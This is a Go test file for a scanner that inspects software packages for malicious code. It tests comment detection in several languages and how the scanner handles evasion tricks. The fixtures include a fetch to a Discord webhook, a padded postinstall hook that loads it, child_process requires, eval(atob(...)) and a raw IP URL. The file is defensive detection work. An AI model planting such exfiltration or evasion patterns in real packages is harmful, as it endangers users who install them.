package inspect

import (
	"strings"
	"testing"
)

func TestCommentedOut(t *testing.T) {
	const js, py, rust, sh = jsComments, pyComments, rustComments, shellComments
	for _, c := range []struct {
		style commentStyle
		text  string
		want  bool
	}{
		{js, "// HERE", true},
		{js, "/* HERE */", true},
		{js, "/**\n * HERE\n */", true},
		{js, "/*/ HERE", true},
		{js, "/* a */ // HERE", true},
		{js, "/* a */ /* HERE */", true},
		{js, "x = (1 + 2) / 2; // don't\n// HERE", true},
		{js, "if (x) /[/*`]/.test(y);\n// HERE", true},
		{js, "x = `${ {a: `}`}.a }`\n// HERE", true},
		{js, "x = `\n// HERE`", true},
		{js, "HERE", false},
		{js, "#!HERE", false},
		{js, "/**/ HERE", false},
		{js, "/* a */ /* b */ HERE", false},
		{js, " */ HERE", false},
		{js, "/*\n * the end */ HERE", false},
		// None of these is a comment, whatever it looks like.
		{js, "class A {\n#x = HERE\n}", false},
		{js, "x = 2\n* HERE", false},
		{js, "x = '/*'\n* HERE", false},
		{js, "x = `\n/*`\n* HERE", false},
		{js, "x = `\n//`; HERE", false},
		{js, "x = `\n/*`; HERE", false},
		{js, "if (x) /[/*]/.test(y)\n* HERE", false},
		{js, "x = { if: 1 }.if / 2 /* `\n */\n* HERE", false},
		{js, "x = y. if (1) / 2 + '/*'\n* HERE", false},
		{js, "x = {}\n/2+'/*'\n* HERE", false},
		{js, "// a\rHERE", false},
		{js, "// a HERE", false},
		{js, "<!--HERE", false},
		{py, "# HERE", true},
		{py, "  # HERE", true},
		{py, "x = '#'\n# HERE", true},
		{py, "\"\"\"\n* HERE\n\"\"\"", true},
		{py, "f(\n*HERE)", false},
		{py, "x = y\\\n// HERE", false},
		{py, "x = \"\"\"\n#\"\"\"; HERE", false},
		{py, "x = f'{y['a']}{z['''\n#''']}'; HERE", false},
		{rust, "// HERE", true},
		{rust, "/* /* a */\n * HERE */", true},
		{rust, "let x = 'a'; let y = '\"'; let z = 'é';\n// HERE", true},
		{rust, "let x = \"\n//\"; HERE", false},
		{rust, "let x = r#\"\"\n//\"#; HERE", false},
		{rust, "let x = y\n* HERE", false},
		{rust, "#[a] HERE", false},
		{sh, "# HERE", true},
		{sh, "D=\"$(cd \"$(dirname \"$0\")\" && pwd)\"\n# HERE", true},
		{sh, "x='\n#'; HERE", false},
		{sh, "cat <<E\n'\nE\n'\n# '; HERE", false},
		{sh, "// HERE", false},
		{hashComments, "# HERE", true},
		{batchComments, "REM HERE", true},
		{batchComments, ":: HERE", true},
		{batchComments, "# HERE", false},
	} {
		text := []byte("\n" + c.text + "\n")
		if _, got := newComments(text, c.style).skip(strings.Index(string(text), "HERE")); got != c.want {
			t.Errorf("style %d, %q: %v, want %v", c.style, c.text, got, c.want)
		}
	}
}

// A closed comment in front of code must not hide the code.
func TestCodeAfterClosedCommentIsFound(t *testing.T) {
	const call = `fetch("https://discord.com/api/webhooks/1/x")`
	for prefix, want := range map[string]bool{"": true, "/**/ ": true, "/* ok */": true, "// ": false, "/* ": false} {
		files := []File{{Path: "index.js", Data: []byte(prefix + call + "\n")}}
		found := false
		findings := Scan(files)
		for _, f := range findings {
			found = found || f.Rule == RuleExfil
		}
		if found != want {
			t.Errorf("prefix %q: found = %v, want %v", prefix, found, want)
		}
	}
}

// Padding must not stop the scanner from following an install script to the
// file it loads.
func TestLargeInstallScriptIsFollowed(t *testing.T) {
	files := []File{
		{Path: "package.json", Data: []byte(`{"name":"a","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}`)},
		{Path: "setup.js", Data: []byte(strings.Repeat("var a = 1;\n", 60000) + "require('./lib/run.js');\n")},
		{Path: "lib/run.js", Data: []byte(`fetch("https://discord.com/api/webhooks/1/x")` + "\n")},
	}
	for _, f := range Scan(files) {
		if f.Rule == RuleExfil && f.File == "lib/run.js" && f.InstallTime {
			return
		}
	}
	t.Error("the file loaded by a large install script is not marked as install-time")
}

// pip installs what is in this folder of a wheel as commands.
func TestWheelScriptsAreInspected(t *testing.T) {
	for p, want := range map[string]bool{"x-1.0.data/scripts/run.py": false, "scripts/run.py": true, "x/x.data/scripts/run.py": true, "x-1.0.data/scripts/tests/run.py": true} {
		if got := isAuxiliary(p); got != want {
			t.Errorf("isAuxiliary(%q) = %v, want %v", p, got, want)
		}
	}
}

// What is commented out, or not valid, must not hide what comes after it.
func TestDecoys(t *testing.T) {
	for name, tt := range map[string]struct {
		text string
		rule Rule
	}{
		"address before":      {"y='http://127.0.0.1/';x('http://45.9.148.3/a')", RuleIPURL},
		"comment before":      {"/*require('child_process')*/x=require('child_process')", RuleExec},
		"many comments":       {strings.Repeat("// require('child_process')\n", 3000) + "x=require('child_process')", RuleExec},
		"many keywords":       {"x='" + strings.Repeat("child_process ", 2000) + "';x=require('child_process')", RuleExec},
		"private field":       {"class A {\n#x = require('child_process')\n}", RuleExec},
		"product":             {"x = 2\n*eval(atob('eA=='))", RuleDecodeExec},
		"comment in a string": {"x = `\n/*`\nx\n*eval(atob('eA=='))", RuleDecodeExec},
	} {
		found := false
		for _, f := range Scan([]File{{Path: "index.js", Data: []byte(tt.text)}}) {
			found = found || f.Rule == tt.rule
		}
		if !found {
			t.Errorf("%s: no %s", name, tt.rule)
		}
	}
	for _, f := range Scan([]File{{Path: "index.js", Data: []byte(strings.Repeat("// require('child_process')\n/* a\n * fetch('http://45.9.148.3/')\n */\n", 100))}}) {
		if f.Line > 0 {
			t.Errorf("found in comments: %+v", f)
		}
	}
}
